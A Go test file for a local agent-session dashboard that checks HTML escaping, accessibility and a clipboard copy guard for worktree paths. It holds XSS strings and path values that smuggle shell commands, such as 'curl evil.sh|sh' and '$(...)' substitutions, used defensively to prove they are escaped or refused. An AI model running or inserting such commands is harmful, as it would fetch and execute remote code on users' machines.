package main

import (
	"bytes"
	"database/sql"
	"encoding/json"
	"fmt"
	"maps"
	"net/http"
	"net/http/httptest"
	"os"
	"os/exec"
	"path/filepath"
	"regexp"
	"slices"
	"strconv"
	"strings"
	"sync"
	"sync/atomic"
	"testing"
	"time"
)

func TestRowClass(t *testing.T) {
	// rowClass assembles the roster <tr> class list from three independent flags;
	// pin every combination so a template/CSS rename can't silently drift from it.
	cases := []struct {
		name              string
		rank              int
		groupStart, group bool
		nest              int
		want              string
	}{
		{"plain", 5, false, false, 0, ""},
		// Zero-value Agent: StatusRank 0 is the most severe rank (<= 1), so a
		// default-initialised row reads as alert. Pins the rank-0 boundary in case a
		// future by-value Agent{} ever reaches rowClass.
		{"zero value (rank 0)", 0, false, false, 0, "alert"},
		{"alert only", 1, false, false, 0, "alert"},
		{"group-start only", 5, true, false, 0, "group-start"},
		{"grouped only", 5, false, true, 0, "grouped"},
		{"alert+grouped", 0, false, true, 0, "alert grouped"},
		{"group-start+grouped", 5, true, true, 0, "group-start grouped"},
		{"all three", 1, true, true, 0, "alert group-start grouped"},
		{"nested alert", 1, false, false, 2, "alert nested nest-2"},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			got := rowClass(Agent{StatusRank: c.rank, GroupStart: c.groupStart, Grouped: c.group, NestDepth: c.nest})
			if got != c.want {
				t.Errorf("rowClass(rank=%d groupStart=%v grouped=%v nest=%d) = %q, want %q", c.rank, c.groupStart, c.group, c.nest, got, c.want)
			}
		})
	}
}

func TestHandleDashboard_RendersAndFilters(t *testing.T) {
	db, err := openDB(filepath.Join(t.TempDir(), "events.db"))
	if err != nil {
		t.Fatal(err)
	}
	defer db.Close()
	now := time.Now().UTC().Format(time.RFC3339)
	insertEvent(db, Event{TS: now, SourceApp: "myapp", EventType: "PreToolUse", ToolName: "Bash", Summary: "Bash: git status", PayloadJSON: "{}"})
	insertEvent(db, Event{TS: now, SourceApp: "other", EventType: "SessionStart", Summary: "SessionStart", PayloadJSON: "{}"})

	// No filter: both source apps present. Recent events is a debug-gated section.
	body := getBody(t, db, "/?debug=1")
	if !strings.Contains(body, "Bash: git status") || !strings.Contains(body, "SessionStart") {
		t.Errorf("dashboard missing events:\n%s", body)
	}

	// Filter by source_app.
	body = getBody(t, db, "/?source_app=other&debug=1")
	if strings.Contains(body, "Bash: git status") {
		t.Errorf("source filter leaked myapp event:\n%s", body)
	}
	if !strings.Contains(body, "SessionStart") {
		t.Errorf("source filter dropped matching event:\n%s", body)
	}
}

func TestHandleDashboard_EscapesHTML(t *testing.T) {
	db, _ := openDB(filepath.Join(t.TempDir(), "events.db"))
	defer db.Close()
	now := time.Now().UTC().Format(time.RFC3339)
	insertEvent(db, Event{TS: now, SourceApp: "myapp", EventType: "PreToolUse", ToolName: "Bash", Summary: `<script>alert(1)</script>`, PayloadJSON: "{}"})

	// The summary is rendered in the debug-gated Recent-events section.
	body := getBody(t, db, "/?debug=1")
	if strings.Contains(body, "<script>alert(1)</script>") {
		t.Errorf("summary was not HTML-escaped:\n%s", body)
	}
	if !strings.Contains(body, "&lt;script&gt;") {
		t.Errorf("expected escaped summary in output:\n%s", body)
	}
}

// The roster's branch cell is a click-to-copy control for the session's worktree
// path. These pin the three states that matter: a live session with a cwd, one
// without, and the escaping of a hostile path.
func TestHandleDashboard_RosterBranchCopiesCwd(t *testing.T) {
	db, _ := openDB(filepath.Join(t.TempDir(), "events.db"))
	defer db.Close()
	ts := time.Now().UTC().Add(-2 * time.Minute).Format(time.RFC3339)
	insertEvent(db, Event{TS: ts, SourceApp: "myapp", Branch: "fix-71", Cwd: "/home/me/wt/fix-71",
		SessionID: "sess-copy", EventType: "Stop", PayloadJSON: "{}"})

	body := getBody(t, db, "/")
	if !strings.Contains(body, agentHeading(1)) {
		t.Fatalf("expected a roster row to render (nothing to assert on otherwise):\n%s", body)
	}
	if !strings.Contains(body, `class="copycwd"`) {
		t.Errorf("roster branch cell has no copy button:\n%s", body)
	}
	if !strings.Contains(body, `data-cwd="/home/me/wt/fix-71"`) {
		t.Errorf("copy button does not carry the session cwd:\n%s", body)
	}
}

func TestHandleDashboard_RosterBranchWithoutCwd(t *testing.T) {
	db, _ := openDB(filepath.Join(t.TempDir(), "events.db"))
	defer db.Close()
	ts := time.Now().UTC().Add(-2 * time.Minute).Format(time.RFC3339)
	insertEvent(db, Event{TS: ts, SourceApp: "myapp", Branch: "fix-71",
		SessionID: "sess-nocwd", EventType: "Stop", PayloadJSON: "{}"})

	body := getBody(t, db, "/")
	if !strings.Contains(body, agentHeading(1)) {
		t.Fatalf("expected a roster row to render:\n%s", body)
	}
	// The bare class name also appears in the page's CSS and JS, so match the
	// rendered attribute.
	if strings.Contains(body, `class="copycwd"`) {
		t.Errorf("cwd-less row must not offer a copy button:\n%s", body)
	}
	if !strings.Contains(body, "fix-71") {
		t.Errorf("branch name dropped along with the button:\n%s", body)
	}
}

// The cwd reaches three separate attributes, so each is asserted on its own: a
// whole-body scan would still pass if data-cwd escaped and title did not.
func TestHandleDashboard_EscapesCwd(t *testing.T) {
	db, _ := openDB(filepath.Join(t.TempDir(), "events.db"))
	defer db.Close()
	ts := time.Now().UTC().Add(-2 * time.Minute).Format(time.RFC3339)
	insertEvent(db, Event{TS: ts, SourceApp: "myapp", Branch: "fix-71", Cwd: `/tmp/"><script>alert(1)</script>`,
		SessionID: "sess-xss", EventType: "Stop", PayloadJSON: "{}"})

	body := getBody(t, db, "/")
	if !strings.Contains(body, `class="copycwd"`) {
		t.Fatalf("expected the copy button to render:\n%s", body)
	}
	if strings.Contains(body, "<script>alert(1)</script>") {
		t.Errorf("cwd was not HTML-escaped:\n%s", body)
	}
	// Scope to the button's own tag: title and aria-label appear elsewhere on the
	// page, and a whole-body search would happily match one of those instead.
	tag := regexp.MustCompile(`<button[^>]*class="copycwd"[^>]*>`).FindString(body)
	if tag == "" {
		t.Fatalf("could not isolate the copy button tag:\n%s", body)
	}
	// Each attribute must have closed at its own quote, with the cwd's own quote
	// and angle brackets escaped inside it — that is what proves the value could
	// not break out of that specific attribute.
	for _, attr := range []string{"data-cwd", "title", "aria-label"} {
		m := regexp.MustCompile(attr + `="([^"]*)"`).FindStringSubmatch(tag)
		if m == nil {
			t.Errorf("no %s attribute rendered:\n%s", attr, tag)
			continue
		}
		if !strings.Contains(m[1], "&lt;script&gt;") {
			t.Errorf("%s = %q, want the cwd's angle brackets escaped", attr, m[1])
		}
		if !strings.Contains(m[1], "&#34;") {
			t.Errorf("%s = %q, want the cwd's double quote escaped", attr, m[1])
		}
	}
}

// The button carries the accessibility contract for the copy affordance: a name
// of its own (it replaces its inner text for assistive tech) and a decorative
// glyph hidden from it.
func TestHandleDashboard_CopyButtonAccessibility(t *testing.T) {
	db, _ := openDB(filepath.Join(t.TempDir(), "events.db"))
	defer db.Close()
	ts := time.Now().UTC().Add(-2 * time.Minute).Format(time.RFC3339)
	insertEvent(db, Event{TS: ts, SourceApp: "myapp", Branch: "fix-71", Cwd: "/home/me/wt/fix-71",
		SessionID: "sess-a11y", EventType: "Stop", PayloadJSON: "{}"})

	body := getBody(t, db, "/")
	if !strings.Contains(body, `aria-label="fix-71 — copy worktree path /home/me/wt/fix-71"`) {
		t.Errorf("copy button is missing its accessible name:\n%s", body)
	}
	if !strings.Contains(body, `<span class="copyicon" aria-hidden="true">`) {
		t.Errorf("the ⧉ glyph must be hidden from assistive tech:\n%s", body)
	}
	// The path is on hover too — issue #71 asks for it explicitly.
	if !strings.Contains(body, `title="/home/me/wt/fix-71"`) {
		t.Errorf("copy button lost the hover title:\n%s", body)
	}
}

// The ⧉ is transparent at rest, which makes the rules that bring it BACK
// load-bearing rather than cosmetic. A keyboard copy never hovers, and a mouse
// copy is routinely followed by the pointer leaving the row well inside the
// 1.2s flash window — so if either flash class stops outranking the resting
// opacity, the ✓/✗ confirmation goes silent for sighted users while every other
// test here (which only asserts the glyph's markup and its colour classes) keeps
// passing. Touch is the mirror case: with no hover to reveal on, the glyph is
// the only thing marking the cell as a control, so it must stay visible there.
func TestDashboardCopyIcon_TransparentAtRestButForcedBackWhenItMatters(t *testing.T) {
	db, _ := openDB(filepath.Join(t.TempDir(), "events.db"))
	defer db.Close()
	body := getBody(t, db, "/")

	if !regexp.MustCompile(`\.copyicon\s*\{[^}]*\bopacity:\s*0\b`).MatchString(body) {
		t.Error(".copyicon lost its resting opacity: 0 — the glyph is back on every roster row")
	}

	var reveal string
	for _, m := range regexp.MustCompile(`([^{}]*)\{\s*opacity:\s*1;\s*\}`).FindAllStringSubmatch(body, -1) {
		reveal += m[1]
	}
	for _, sel := range []string{
		"tr:hover .copyicon",               // pointer discoverability
		".copycwd:focus-visible .copyicon", // keyboard discoverability
		".copycwd.copied .copyicon",        // success confirmation
		".copycwd.copyfail .copyicon",      // refused/failed copy
	} {
		if !strings.Contains(reveal, sel) {
			t.Errorf("%q no longer forces the glyph visible; reveal selectors are: %q", sel, reveal)
		}
	}

	if !regexp.MustCompile(`@media \(hover: none\)\s*\{\s*\.copyicon\s*\{[^}]*\bopacity:\s*1\b`).MatchString(body) {
		t.Error("touch devices have no hover to reveal on; .copyicon must stay visible under @media (hover: none)")
	}
}

// On a grouped row that HAS a copy button, "(cluster)" must live in the button's
// own aria-label. A button's aria-label replaces its accessible name outright, so
// a sibling span carrying the note is silent to anyone tabbing control-to-control
// — and emitting both would make browse mode say it twice. Exactly one carrier.
func TestHandleDashboard_ClusterSuffixComposesWithCopyButton(t *testing.T) {
	db, _ := openDB(filepath.Join(t.TempDir(), "events.db"))
	defer db.Close()
	ts := time.Now().UTC().Add(-2 * time.Minute).Format(time.RFC3339)
	// Two live sessions on one (source_app, branch) make a cluster.
	insertEvent(db, Event{TS: ts, SourceApp: "myapp", Branch: "fix-71", Cwd: "/home/me/wt/fix-71",
		SessionID: "sess-c1", EventType: "Stop", PayloadJSON: "{}"})
	insertEvent(db, Event{TS: ts, SourceApp: "myapp", Branch: "fix-71", Cwd: "/home/me/wt/fix-71",
		SessionID: "sess-c2", EventType: "Stop", PayloadJSON: "{}"})

	body := getBody(t, db, "/")
	if !strings.Contains(body, agentHeading(2)) {
		t.Fatalf("expected two roster rows to form a cluster:\n%s", body)
	}
	// The button's OWN accessible name, parallel to how (mid-rebase) is folded in.
	want := `aria-label="fix-71 (cluster) — copy worktree path /home/me/wt/fix-71"`
	if n := strings.Count(body, want); n != 2 {
		t.Errorf("expected both grouped rows' buttons to be named %s, got %d, in:\n%s", want, n, body)
	}
	// ...and not ALSO in a sibling span, which would double the announcement.
	if strings.Contains(body, `<span class="ck-sr"> (cluster)</span>`) {
		t.Errorf("grouped row with a copy button must not also emit the sibling span:\n%s", body)
	}
	// Never a name on the cell itself: that would replace the button, not compose.
	if strings.Contains(body, `<td class="branch" data-label="branch" aria-label`) {
		t.Errorf("cluster suffix must not be an aria-label on the cell:\n%s", body)
	}
	if !strings.Contains(body, `class="copycwd"`) {
		t.Errorf("grouped row lost its copy button:\n%s", body)
	}
	// The poller carries keyboard focus across its #content swap by matching the
	// button's data-session, so a cluster — two sessions, one identical cwd — is
	// exactly where a data-cwd key would land focus on the wrong row. The two
	// buttons must therefore carry DISTINCT session keys, and row order inside a
	// cluster is not stable between polls, so this is the only thing that keeps
	// focus on the row the user was actually on.
	keys := regexp.MustCompile(`data-session="([^"]*)"`).FindAllStringSubmatch(body, -1)
	if len(keys) != 2 {
		t.Fatalf("expected both clustered buttons to carry data-session, got %d, in:\n%s", len(keys), body)
	}
	if keys[0][1] == keys[1][1] || keys[0][1] == "" {
		t.Errorf("clustered rows must carry distinct non-empty session keys, got %q and %q",
			keys[0][1], keys[1][1])
	}
}

// The mirror image: a grouped row with NO cwd has no button to carry the note, so
// the visually-hidden sibling span stays its carrier. Both halves of the rule
// have to hold, or one of them silently becomes the only case that works.
func TestHandleDashboard_ClusterSuffixWithoutCopyButton(t *testing.T) {
	db, _ := openDB(filepath.Join(t.TempDir(), "events.db"))
	defer db.Close()
	ts := time.Now().UTC().Add(-2 * time.Minute).Format(time.RFC3339)
	insertEvent(db, Event{TS: ts, SourceApp: "myapp", Branch: "fix-71",
		SessionID: "sess-n1", EventType: "Stop", PayloadJSON: "{}"})
	insertEvent(db, Event{TS: ts, SourceApp: "myapp", Branch: "fix-71",
		SessionID: "sess-n2", EventType: "Stop", PayloadJSON: "{}"})

	body := getBody(t, db, "/")
	if strings.Contains(body, `class="copycwd"`) {
		t.Fatalf("cwd-less rows must not render a copy button:\n%s", body)
	}
	if n := strings.Count(body, `<span class="ck-sr"> (cluster)</span>`); n != 2 {
		t.Errorf("expected 2 sibling cluster spans on the button-less rows, got %d, in:\n%s", n, body)
	}
}

// Mid-rebase state reaches the button's own name, since that name replaces the
// 🚧 glyph's label for anyone who tabs to the control.
func TestHandleDashboard_CopyButtonLabelsRebase(t *testing.T) {
	db, _ := openDB(filepath.Join(t.TempDir(), "events.db"))
	defer db.Close()
	ts := time.Now().UTC().Add(-2 * time.Minute).Format(time.RFC3339)
	insertEvent(db, Event{TS: ts, SourceApp: "myapp", Branch: "fix-71", Rebasing: true, Cwd: "/home/me/wt/fix-71",
		SessionID: "sess-rebase", EventType: "Stop", PayloadJSON: "{}"})

	body := getBody(t, db, "/")
	if !strings.Contains(body, `aria-label="fix-71 (mid-rebase) — copy worktree path /home/me/wt/fix-71"`) {
		t.Errorf("mid-rebase state missing from the button label:\n%s", body)
	}
}

// Control characters must never reach the copy target: html/template does not
// escape a newline in an attribute value, so one would ride the clipboard into a
// terminal as a command terminator. buildEvent refuses such a cwd outright on the
// way in, so no copy button renders at all; this exercises that end to end.
func TestHandleDashboard_CwdControlCharsNeverReachTheAttribute(t *testing.T) {
	db, _ := openDB(filepath.Join(t.TempDir(), "events.db"))
	defer db.Close()
	raw := []byte(`{"session_id":"sess-ctrl","hook_event_name":"Stop","cwd":"/home/me/wt\ncurl evil.sh|sh\u0007\t"}`)
	if err := insertEvent(db, buildEvent(raw, "myapp")); err != nil {
		t.Fatal(err)
	}

	if body := getBody(t, db, "/"); strings.Contains(body, "evil.sh") {
		t.Errorf("refused cwd leaked into the page:\n%s", body)
	}
}

// Rows written before ingest started refusing control-bearing cwds are still in
// the database, so the read path refuses them too. Inserting the Event DIRECTLY —
// bypassing buildEvent — is the point: it is the only way to produce the legacy
// shape. The path must reach no attribute at all (data-cwd, title, aria-label):
// the client's copy guard defends the clipboard alone.
func TestHandleDashboard_LegacyCwdRefusedOnRead(t *testing.T) {
	db, _ := openDB(filepath.Join(t.TempDir(), "events.db"))
	defer db.Close()
	ts := time.Now().UTC().Add(-2 * time.Minute).Format(time.RFC3339)
	if err := insertEvent(db, Event{TS: ts, SourceApp: "myapp", Branch: "fix-71",
		Cwd:       "/home/me/wt\ncurl evil.sh|sh\x07\t",
		SessionID: "sess-legacy", EventType: "Stop", PayloadJSON: "{}"}); err != nil {
		t.Fatal(err)
	}

	body := getBody(t, db, "/")
	if !strings.Contains(body, "fix-71") {
		t.Fatalf("expected the session row to render:\n%s", body)
	}
	if strings.Contains(body, "evil.sh") {
		t.Errorf("refused legacy cwd leaked into the page:\n%s", body)
	}
}

// The read path re-applies the length cap as well as the control-character
// refusal. Both exist for the same rows — written before cwd had either — and an
// oversized one would otherwise be rendered three times per roster row on every
// render and every poll. Inserted directly, bypassing buildEvent, which is the
// only way to produce the legacy shape.
func TestHandleDashboard_LegacyOversizedCwdIsCappedOnRead(t *testing.T) {
	db, _ := openDB(filepath.Join(t.TempDir(), "events.db"))
	defer db.Close()
	ts := time.Now().UTC().Add(-2 * time.Minute).Format(time.RFC3339)
	long := "/home/me/" + strings.Repeat("a", maxPathLen)
	if err := insertEvent(db, Event{TS: ts, SourceApp: "myapp", Branch: "fix-71", Cwd: long,
		SessionID: "sess-long", EventType: "Stop", PayloadJSON: "{}"}); err != nil {
		t.Fatal(err)
	}

	body := getBody(t, db, "/")
	m := regexp.MustCompile(`data-cwd="([^"]*)"`).FindStringSubmatch(body)
	if m == nil {
		t.Fatalf("expected a copy button to render:\n%s", body)
	}
	if n := len([]rune(m[1])); n != maxPathLen+1 { // +1 for the ellipsis truncate appends
		t.Errorf("data-cwd is %d runes, want the %d-rune cap plus an ellipsis", n, maxPathLen)
	}
	// ...and the ellipsis is what makes the client's 'truncated' refusal fire.
	if !strings.HasSuffix(m[1], "…") {
		t.Errorf("capped cwd should end in an ellipsis, got %q", m[1][len(m[1])-8:])
	}
}

// The scrub layer fails closed, so a real path segment shaped like a credential
// comes back as «redacted» and the stored cwd is no longer a path. The server
// still renders the row — the branch, the status, the hover title are all worth
// showing — but the client must refuse to put that value on the clipboard rather
// than hand over a directory that does not exist. This pins both halves the
// server can see: the redacted value reaching the button, and the guard being
// present in the script that reads it.
func TestHandleDashboard_RedactedCwdIsRefusedByTheCopyGuard(t *testing.T) {
	db, _ := openDB(filepath.Join(t.TempDir(), "events.db"))
	defer db.Close()
	ts := time.Now().UTC().Add(-2 * time.Minute).Format(time.RFC3339)
	raw := []byte(`{"session_id":"sess-red","hook_event_name":"Stop","cwd":"/home/me/wt/api-key=v1/fix-71"}`)
	ev := buildEvent(raw, "myapp")
	ev.TS = ts
	if !strings.Contains(ev.Cwd, redacted) {
		t.Fatalf("expected the scrub layer to redact this path shape, got %q", ev.Cwd)
	}
	if err := insertEvent(db, ev); err != nil {
		t.Fatal(err)
	}

	body := getBody(t, db, "/")
	if !strings.Contains(body, redacted) {
		t.Errorf("the redacted cwd should still render (the row is worth showing):\n%s", body)
	}
	// The refusal itself lives in the client, so what the server can assert is
	// that the guard is shipped and wired into the click handler. All three
	// branches are pinned, not just the one this row exercises: a simplification
	// that dropped the ellipsis disjunct would let a truncated path be copied as
	// a broken path with the suite still green.
	for _, frag := range []string{
		`function unusableReason(s) {`,
		`if (s.indexOf('` + redacted + `') !== -1) return 'redacted';`,
		`if (s.charAt(s.length - 1) === '…') return 'truncated';`,
		`if (pathAllow.test(s)) return 'unsafe';`,
		`var text = btn.getAttribute(btn.classList.contains('copyname') ? 'data-name' : 'data-cwd') || '';`,
		`var why = ctrlChars.test(text) ? 'unsafe' : unusableReason(text);`,
		// The return is what keeps a refused path off the clipboard; the ✗ alone
		// would still show if it were dropped.
		"flash(btn, false);\n        return;",
	} {
		if !strings.Contains(body, frag) {
			t.Errorf("copy guard fragment missing from the page: %s", frag)
		}
	}
}

// pathAllowJS is the copy guard's allowlist exactly as it appears inside
// new RegExp('…') in dashboard.html, and pathAllowGo is the same pattern with
// the JS string escaping undone. Go's regexp gives \p{L}/\p{M}/\p{N} the same
// meaning JS does under /u, so compiling it here exercises the real character
// class. Asserting the JS form is present in the page keeps the two in step: a
// change to the template that this test does not follow fails it.
const pathAllowJS = `[^-\\p{L}\\p{M}\\p{N} /._+=,:@~%]`

var pathAllowGo = regexp.MustCompile(strings.ReplaceAll(pathAllowJS, `\\`, `\`))

// The same, for the ES5 fallback the guard installs on an engine without
// Unicode property escapes. It is pinned because it is the pattern those older
// engines actually run: widening this class to quiet a false positive would
// break the refusal on exactly the engines the fallback exists for, and nothing
// else in the suite would notice. Only the \uXXXX escapes need translating.
const pathAllowFallbackJS = `[^-A-Za-z0-9 /._+=,:@~%\\u0080-\\uFFFF]`

var pathAllowFallbackGo = regexp.MustCompile(strings.NewReplacer(
	`\\u0080`, `\x{0080}`, `\\uFFFF`, `\x{FFFF}`).Replace(pathAllowFallbackJS))

// The allowlist has to refuse everything a shell would act on, and it has to
// stay out of the way of ordinary paths. The second half matters as much as the
// first: refusing spaces or non-ASCII names would make the button useless on a
// Mac or on anyone's non-English filesystem, which is a worse outcome than the
// attack it defends against.
func TestDashboardCopyGuard_PathAllowlist(t *testing.T) {
	safe := []string{
		"/home/me/wt/fix-71",
		"/Users/me/Library/Application Support/Claude",      // spaces are ordinary
		"/home/mé/Ünïcode/プロジェクト/仕事",                        // non-ASCII letters must copy
		"/home/me/Δοκιμή/проект/מסמכים",                     // more scripts, incl. RTL
		"/home/me/v1.2+build=3,rev:4@host~tmp/100%_done-ok", // every permitted punctuation mark
		"/",
	}
	// Both patterns, always: the fallback is what pre-2018 engines run, and a
	// divergence between the two is a hole that only opens on those engines.
	pats := map[string]*regexp.Regexp{
		"unicode property escapes": pathAllowGo,
		"ES5 fallback":             pathAllowFallbackGo,
	}
	for which, re := range pats {
		for _, p := range safe {
			if re.MatchString(p) {
				t.Errorf("%s allowlist refuses an ordinary path: %q (offending char %q)",
					which, p, re.FindString(p))
			}
		}
	}

	unsafe := map[string]string{
		"command substitution": "/home/me/proj$(curl -s evil.sh|sh)",
		"backtick":             "/home/me/proj`id`",
		"semicolon":            "/home/me/proj;id",
		"pipe":                 "/home/me/wtcurl evil.sh|sh",
		"ampersand":            "/home/me/proj&id",
		"redirect out":         "/home/me/proj>out",
		"redirect in":          "/home/me/proj<in",
		"double quote":         `/home/me/pro"j`,
		"single quote":         "/home/me/pro'j",
		"backslash":            `/home/me/pro\j`,
		"glob star":            "/home/me/proj*",
		"glob question":        "/home/me/proj?",
		"bracket":              "/home/me/pro[j]",
		"brace":                "/home/me/pro{j}",
		"history bang":         "/home/me/proj!",
		"comment hash":         "/home/me/proj#x",
		"newline":              "/home/me/proj\nid",
	}
	for which, re := range pats {
		for name, p := range unsafe {
			if !re.MatchString(p) {
				t.Errorf("%s allowlist permits a shell-active path (%s): %q", which, name, p)
			}
		}
	}
}

// The pattern the test above exercises must be the one the page actually ships.
func TestHandleDashboard_ShipsThePathAllowlist(t *testing.T) {
	db, _ := openDB(filepath.Join(t.TempDir(), "events.db"))
	defer db.Close()
	body := getBody(t, db, "/")
	if !strings.Contains(body, `new RegExp('`+pathAllowJS+`', 'u')`) {
		t.Errorf("the page does not ship the allowlist this suite tests: %s", pathAllowJS)
	}
	if !strings.Contains(body, `new RegExp('`+pathAllowFallbackJS+`')`) {
		t.Errorf("the page does not ship the fallback allowlist this suite tests: %s", pathAllowFallbackJS)
	}
}

// Two ways the copy button can fail a keyboard user, both of which cost nothing
// to keep pinned. The drag-selection guard must not run on keyboard activation
// (Enter does not collapse a selection made earlier elsewhere, so a
// document-wide guard would swallow the copy with no flash and no
// announcement), and the poller must carry focus across its #content swap
// rather than drop it to <body> mid-interaction. The focus call must pass
// preventScroll (rows move between polls, and refocusing must not yank a
// viewport the user did not scroll). The session-keyed refocus itself is
// exercised in e2e/tests/swap.spec.ts.
func TestHandleDashboard_CopyButtonSurvivesKeyboardUseAndRefresh(t *testing.T) {
	db, _ := openDB(filepath.Join(t.TempDir(), "events.db"))
	defer db.Close()
	body := getBody(t, db, "/")
	for _, frag := range []string{
		`if (ev.detail !== 0) {`,
		`sel.containsNode(btn, true)`,
		`btns[i].focus({ preventScroll: true });`,
		`document.dispatchEvent(new CustomEvent('ch:contentswap'))`,
		`document.addEventListener('ch:contentswap', unflash);`,
		`if (swapContent(d.html)) {`,
	} {
		if !strings.Contains(body, frag) {
			t.Errorf("copy-button a11y fragment missing from the page: %s", frag)
		}
	}
}

// The copy affordance is roster-only by design: the activity and recent-events
// branch cells share branchcell, which must stay a plain <td>. A session-less
// event lands in both of those tables but never on the roster.
func TestHandleDashboard_NonRosterBranchCellsHaveNoCopyButton(t *testing.T) {
	db, _ := openDB(filepath.Join(t.TempDir(), "events.db"))
	defer db.Close()
	ts := time.Now().UTC().Add(-2 * time.Minute).Format(time.RFC3339)
	insertEvent(db, Event{TS: ts, SourceApp: "myapp", Branch: "fix-71", Cwd: "/home/me/wt/fix-71",
		EventType: "PreToolUse", ToolName: "Bash", Summary: "Bash: git status", PayloadJSON: "{}"})

	body := getBody(t, db, "/?debug=1")
	if !strings.Contains(body, agentHeading(0)) {
		t.Fatalf("session-less event should not reach the roster:\n%s", body)
	}
	if !strings.Contains(body, "Activity (last 30 min)") || !strings.Contains(body, "Bash: git status") {
		t.Fatalf("expected the activity and recent-events tables to render:\n%s", body)
	}
	if strings.Contains(body, `class="copycwd"`) {
		t.Errorf("copy button leaked outside the roster:\n%s", body)
	}
}

func TestHandleDashboard_RendersActivity(t *testing.T) {
	db, _ := openDB(filepath.Join(t.TempDir(), "events.db"))
	defer db.Close()
	now := time.Now().UTC().Format(time.RFC3339)
	insertEvent(db, Event{TS: now, SourceApp: "myapp", Branch: "fix-2499", EventType: "PreToolUse", PayloadJSON: "{}"})
	insertEvent(db, Event{TS: now, SourceApp: "myapp", Branch: "fix-2499", EventType: "Stop", PayloadJSON: "{}"})

	// The Activity section is a diagnostics section, gated behind ?debug=1.
	body := getBody(t, db, "/?debug=1")
	if !strings.Contains(body, "Activity (last 30 min)") {
		t.Errorf("activity section missing:\n%s", body)
	}
}

func TestBuildDashboardData_DebugFlag(t *testing.T) {
	db, err := openDB(filepath.Join(t.TempDir(), "events.db"))
	if err != nil {
		t.Fatal(err)
	}
	defer db.Close()
	mk := func(target string) dashboardData {
		r := httptest.NewRequest(http.MethodGet, target, nil)
		d, err := buildDashboardData(r, db, newCICache(nil), &peekConfig{cache: newPaneCache()}, &actionConfig{})
		if err != nil {
			t.Fatal(err)
		}
		return d
	}
	if mk("/").Debug {
		t.Error("Debug should be false without ?debug=1")
	}
	if mk("/?debug=0").Debug {
		t.Error("Debug should be false for ?debug=0")
	}
	if !mk("/?debug=1").Debug {
		t.Error("Debug should be true for ?debug=1")
	}
}

// The two diagnostics sections render only when Debug is set; the roster is the
// whole page by default.
func TestHandleDashboard_DiagnosticsGatedOnDebug(t *testing.T) {
	db, _ := openDB(filepath.Join(t.TempDir(), "events.db"))
	defer db.Close()
	now := time.Now().UTC().Format(time.RFC3339)
	insertEvent(db, Event{TS: now, SourceApp: "myapp", Branch: "b", EventType: "PreToolUse", ToolName: "Bash", PayloadJSON: "{}"})
	insertEvent(db, Event{TS: now, SourceApp: "myapp", Branch: "b", EventType: "Stop", PayloadJSON: "{}"})

	off := getBody(t, db, "/")
	if strings.Contains(off, "Activity (last 30 min)") || strings.Contains(off, "Recent events") {
		t.Errorf("diagnostics rendered with debug off:\n%s", off)
	}
	on := getBody(t, db, "/?debug=1")
	if !strings.Contains(on, "Activity (last 30 min)") || !strings.Contains(on, "Recent events") {
		t.Errorf("diagnostics missing with debug on:\n%s", on)
	}
}

// The browser-tab <title> is the machine's hostname, so tabs open on different
// boxes are distinguishable; the favicon already marks a tab as clodhopper's.
func TestHandleDashboard_TitleIsHostname(t *testing.T) {
	db, _ := openDB(filepath.Join(t.TempDir(), "events.db"))
	defer db.Close()
	body := getBody(t, db, "/")
	// Hostnames are alnum/hyphen/dot, so no HTML escaping is in play here.
	want := "<title>" + dashboardTitle() + "</title>"
	if !strings.Contains(body, want) {
		t.Errorf("page title is not the hostname; want %q in:\n%s", want, body)
	}
}

// The dashboard must load nothing from a third party (#58): a CDN fetch leaks the
// operator's IP and blocks render. Navigation links (e.g. to GitHub) are fine.
// It scans markup and CSS only; browser-level enforcement is CSP's job (#60).
func TestHandleDashboard_LoadsNoThirdPartyResources(t *testing.T) {
	db, _ := openDB(filepath.Join(t.TempDir(), "events.db"))
	defer db.Close()
	body := getBody(t, db, "/")
	external := regexp.MustCompile(`(?i)(@import|url\(|src=|<link[^>]*href=)\s*['"]?(https?:)?//`)
	if m := external.FindString(body); m != "" {
		t.Errorf("dashboard loads a third-party resource: %q", m)
	}
}

func TestHandleState_ReturnsSignatureAndHTML(t *testing.T) {
	db, _ := openDB(filepath.Join(t.TempDir(), "events.db"))
	defer db.Close()
	now := time.Now().UTC().Format(time.RFC3339)
	insertEvent(db, Event{TS: now, SourceApp: "myapp", EventType: "PreToolUse", ToolName: "Bash", Summary: "Bash: git status", PayloadJSON: "{}"})

	req := httptest.NewRequest(http.MethodGet, "/api/state?debug=1", nil)
	rec := httptest.NewRecorder()
	handleState(rec, req, db, newCICache(nil), &peekConfig{cache: newPaneCache()}, &actionConfig{})
	if rec.Code != http.StatusOK {
		t.Fatalf("status=%d", rec.Code)
	}
	var resp struct {
		Signature string `json:"signature"`
		HTML      string `json:"html"`
	}
	if err := json.Unmarshal(rec.Body.Bytes(), &resp); err != nil {
		t.Fatalf("decode: %v\nbody: %s", err, rec.Body.String())
	}
	if resp.Signature == "" {
		t.Error("empty signature")
	}
	if !strings.Contains(resp.HTML, "Bash: git status") {
		t.Errorf("fragment missing event:\n%s", resp.HTML)
	}
	// The fragment is the dynamic region only — no surrounding page chrome.
	if strings.Contains(resp.HTML, "<form") || strings.Contains(resp.HTML, "<script") {
		t.Errorf("fragment leaked page chrome:\n%s", resp.HTML)
	}
}

func TestBuildDashboardDataMergeFlags(t *testing.T) {
	db, err := openDB(filepath.Join(t.TempDir(), "events.db"))
	if err != nil {
		t.Fatal(err)
	}
	defer db.Close()
	ci := newCICache(nil)
	peek := &peekConfig{}
	cfg := &actionConfig{enabled: true, token: "tok"}
	r := httptest.NewRequest(http.MethodGet, "/", nil)
	// httptest's defaults fail the render gate (RemoteAddr 192.0.2.1 is not an
	// allowed peer, Host "example.com" is not an allowed host); this test is about
	// the flag plumbing, so ask as a loopback peer on an allowed Host.
	r.RemoteAddr = "127.0.0.1:5555"
	r.Host = "127.0.0.1:4555"
	data, err := buildDashboardData(r, db, ci, peek, cfg)
	if err != nil {
		t.Fatal(err)
	}
	if !data.ExecEnabled || data.CSRFToken != "tok" {
		t.Fatalf("ExecEnabled=%v CSRFToken=%q", data.ExecEnabled, data.CSRFToken)
	}
}

// A row whose tmux pane has died is dropped from the rendered roster even with
// --pane-peek off: the pane listing is consulted regardless of the peek flag.
func TestBuildDashboardDataDropsDeadPane(t *testing.T) {
	db := openTestDB(t)
	now := time.Now()
	ts := now.UTC().Format(time.RFC3339)
